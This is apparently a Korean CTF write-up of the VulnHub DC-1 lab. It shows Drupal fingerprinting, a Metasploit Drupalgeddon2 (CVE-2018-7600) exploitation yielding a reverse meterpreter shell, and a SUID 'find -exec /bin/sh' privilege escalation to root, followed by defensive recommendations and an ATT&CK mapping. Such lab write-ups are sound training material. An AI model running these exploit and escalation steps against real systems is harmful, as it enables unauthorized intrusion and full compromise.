# DC-1

Drupal 7의 **Drupalgeddon2(CVE-2018-7600)** 원격 코드 실행으로 `www-data` 쉘을 얻고, SUID가 걸린 `find` 바이너리로 root까지 권한을 상승시켰다.

> 로컬 호스트 전용 네트워크의 격리된 랩. 대상 `192.168.x.133`, 공격자 VM `192.168.x.132`.

---

## 1. 정찰 — 포트/서비스 스캔

```bash
sudo nmap -sn 192.168.x.0/24
sudo nmap -sV -sC -p- 192.168.x.133 -oN dc1.txt
```

![호스트 디스커버리](images/dc-1/01_host-discovery.png)
![nmap 포트/서비스 스캔](images/dc-1/02_nmap-portscan.png)

| 포트 | 서비스 | 비고 |
|---|---|---|
| 22 | SSH | OpenSSH 6.0p1 (Debian) |
| 80 | HTTP | Apache 2.2.22, **Drupal 7** |
| 111 | rpcbind | RPC 포트매퍼 |

핵심은 80번의 Drupal 7. `-sC`가 `http-generator: Drupal 7`과 robots.txt의 Drupal 경로까지 이미 노출시켜줬다.

## 2. CMS 핑거프린팅 확인

버전 단서를 교차 확인했다.

- **robots.txt**: `/includes/`, `/misc/`, `/modules/`, `/CHANGELOG.txt` 등 Drupal 특유 경로
- **web.config**: `index.php?q={R:1}` 리라이트 — Drupal clean URL 규칙
- **CHANGELOG.txt**: robots.txt엔 있으나 실제 접근은 404(버전 핑거프린팅 차단 패턴). Generator 메타태그로 확정:

```bash
curl -s http://192.168.x.133/ | grep -i generator
# <meta name="Generator" content="Drupal 7 (http://drupal.org)" />
```

> **rpcbind(111) 점검 메모:** 등록된 RPC 서비스를 확인했으나 rpcbind·status뿐이고 NFS/mountd가 없어 악용 경로가 없었다. CTF 관점에선 제외지만, **실제 점검이라면 "불필요한 RPC 서비스 노출"은 그 자체로 지적 항목**이다(익스플로잇 가능 여부와 무관). 두 관점의 평가 기준이 다르다.

## 3. 익스플로잇 — Drupalgeddon2 (Metasploit)

```bash
searchsploit drupal 7
```

![searchsploit drupal 7](images/dc-1/03_searchsploit-drupal7.png)

Drupal 7.58 이전 전 버전에 적용되고 안정적인 모듈이 있는 **Drupalgeddon2(CVE-2018-7600)**를 선택했다. (`droopescan`도 시도했으나 의존 라이브러리가 최신 Python에서 동작하지 않아 수동 핑거프린팅으로 우회.)

```
use exploit/unix/webapp/drupal_drupalgeddon2
set RHOSTS 192.168.x.133
run
```

![msf search](images/dc-1/04_msf-search.png)
![show options](images/dc-1/05_msf-options.png)

**첫 시도는 세션이 안 열렸다.** LHOST(`192.168.y.132`)와 RHOSTS(`192.168.x.133`)가 서로 다른 서브넷이라, 타깃이 LHOST로 되돌아오는 리버스 연결이 라우팅되지 않았다. LHOST를 타깃과 같은 대역으로 고치자 meterpreter 세션이 열렸다.

```
set LHOST 192.168.x.132
run
# Meterpreter session 1 opened ...
id   # uid=33(www-data)
```

![익스플로잇 성공 + SUID 탐색](images/dc-1/06_exploit-session-privesc.png)

> 발목을 잡은 건 취약점이 아니라 **네트워크 서브넷 불일치**였다. 리버스 쉘이 안 터지면 LHOST/RHOSTS 대역부터 확인하는 습관.

## 4. 권한 상승 — SUID find

```bash
find / -perm -4000 -type f 2>/dev/null
```

목록에 **`/usr/bin/find`**가 SUID로 걸려 있었다. `find`는 `-exec`로 임의 명령을 실행할 수 있고, SUID가 붙어 있으면 그 명령이 root로 실행된다(GTFOBins 고전 기법).

```bash
find . -exec /bin/sh \; -quit
id    # euid=0(root)
```

`/bin/sh`가 dash라 `-p` 옵션에서 한 번 막혔고, `-p`를 빼자 SUID 덕에 euid가 유지돼 root가 됐다.

## 5. flag 수집

```bash
find / -name "flag*" 2>/dev/null
cat /root/thefinalflag.txt   # root 전용 → 권한 상승 증명
```

![flag 위치 열거](images/dc-1/07_flag-enum.png)
![최종 flag](images/dc-1/08_final-flag.png)

---

## 방어 관점

- Drupal 코어를 최신 보안 패치로 업데이트(Drupalgeddon2는 7.58에서 수정).
- 꼭 필요하지 않은 바이너리의 SUID 비트 제거(`find`·`vim`·`nmap` 등 GTFOBins 등재 바이너리 특히 주의).
- 웹서버 계정(www-data) 권한 최소화, 불필요한 명령 실행 경로 차단.

## 참고 — 실습 랩과 실제 공격의 차이

이 머신은 공격자 VM과 타깃이 같은 서브넷에 있어 바로 스캔이 됐지만, 이는 **"이미 내부망에 발을 들인 상태"를 가정한 셋업**이다. 실제 외부 공격은 공인 경계면만 보이므로 OSINT로 공인 자산을 식별하고, 초기 침투(웹 취약점 또는 피싱)로 내부 발판을 만든 뒤, 장악한 호스트를 거쳐(pivoting) 내부를 스캔한다. 방화벽이 inbound는 막아도 outbound는 느슨하다는 점을 이용해 **내부 호스트가 공격자 서버로 먼저 연결**하는 리버스 쉘/C2 구조가 쓰인다. VulnHub 머신은 전체 킬체인 중 "초기 침투 이후" 조각을 떼어낸 것으로 이해하면 된다.

## MITRE ATT&CK 매핑

| 수행 내용 | Tactic | Technique | ID |
|---|---|---|---|
| nmap 호스트/서비스 스캔 | Reconnaissance | Active Scanning | T1595 |
| robots.txt·generator로 Drupal 핑거프린팅 | Reconnaissance | Gather Victim Host Information: Software | T1592.002 |
| Drupalgeddon2 RCE | Initial Access | Exploit Public-Facing Application | T1190 |
| SUID `find`로 root | Privilege Escalation | Abuse Elevation Control Mechanism: Setuid and Setgid | T1548.001 |

## 사용 도구

`nmap` · `curl` · `searchsploit` · Metasploit(`drupal_drupalgeddon2`) · `rpcinfo` · GTFOBins(`find`)
